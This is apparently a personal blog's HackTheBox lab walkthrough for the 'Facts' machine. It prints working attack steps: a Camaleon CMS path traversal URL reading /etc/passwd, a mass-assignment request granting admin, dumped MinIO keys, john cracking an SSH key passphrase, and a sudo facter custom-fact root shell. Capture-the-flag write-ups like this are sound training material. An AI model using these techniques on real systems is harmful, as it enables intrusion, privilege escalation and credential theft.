---
title: "Hackthebox Facts Walkthrough"
description: "Hackthebox Facts Walkthrough"
date: 2026-11-04 19:52:04 +0530
categories: [Walkthrough]
tags: [hackthebox,Facts,Walkthrough,Linux]
image :
    path : /assets/img/facts/banner.png
---

- Facts is a Linux Medium Level Machine . it runs a Camaleon CMS with a private-file download that i turn into arbitrary file read , escalate my own account to admin through a mass-assignment bug to pull MinIO keys , grab a passphrase-protected SSH key from the bucket , and finally abuse a `sudo facter` rule by loading a custom fact as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SSH , an nginx site on `facts.htb` , and a MinIO server on a high port .

```
$ nmap -sC -sV -p- 10.129.226.23 --min-rate=5000 -oN facts.nmap

22/tcp    open  ssh     OpenSSH 9.9p1 Ubuntu
80/tcp    open  http    nginx 1.26.3 (facts.htb)
54321/tcp open  http    MinIO (Golang net/http)
```

![](/assets/img/facts/20260202152622.png)

- the site is built on Camaleon CMS ( Ruby on Rails ) . registering an account and poking at the admin area , i find the media download endpoint .

![](/assets/img/facts/20260202154138.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- Camaleon's `download_private_file` is vulnerable to path traversal ( GHSA-cp65-5m9r-vc2c ) , so i can read any file on disk , starting with `/etc/passwd` to enumerate users .

```
http://facts.htb/admin/media/download_private_file?file=../../../../../../etc/passwd

trivia:x:1000:1000:facts.htb:/home/trivia:/bin/bash
william:x:1001:1001::/home/william:/bin/bash
```

- the MinIO server needs access keys . there's a mass-assignment bug in the profile update where i can slip `password[role]=admin` into the request and promote my own account .

![](/assets/img/facts/20260203100227.png)

- as admin i reach the settings and pull the MinIO access key , secret key and bucket name .

![](/assets/img/facts/20260203100427.png)

```
accesskey  : AKIA4B2E20E112414BDF
secretkey  : jQUQVUWyXx9Ig0ou4TdGu3lWZf5A4OkeiuBZuhx/
bucket     : randomfacts
```

- i point the `mc` client at the bucket and find an `internal` prefix holding an SSH key .

```
$ ./mc alias set facts http://facts.htb:54321 <accesskey> <secretkey>
$ ./mc ls facts/internal/.ssh/
authorized_keys
id_ed25519
```

- the key is passphrase-protected , but john cracks it quickly , and i SSH in as trivia .

```
$ ssh2john id_ed25519 >> hash.txt
$ john -w=/usr/share/wordlists/rockyou.txt hash.txt
dragonballz      (id_ed25519)
$ ssh trivia@facts.htb -i id_ed25519
trivia@facts:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `sudo -l` shows trivia can run `facter` as root .

```
trivia@facts:~$ sudo -l
    (ALL) NOPASSWD: /usr/bin/facter
```

- facter loads custom facts ( Ruby files ) from a directory passed with `--custom-dir` . so i drop a one-line Ruby fact that spawns a shell and run facter as root against that directory .

```
trivia@facts:/tmp/rev$ echo 'exec "/bin/sh"' > /tmp/rev/rev.rb
trivia@facts:/tmp/rev$ sudo /usr/bin/facter --custom-dir=/tmp/rev
# cat /root/root.txt
```

- Facts done . a Camaleon CMS traversal for arbitrary file read , a mass-assignment self-promotion to grab MinIO keys , a cracked SSH key out of the bucket , and a `sudo facter` custom-fact abused for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
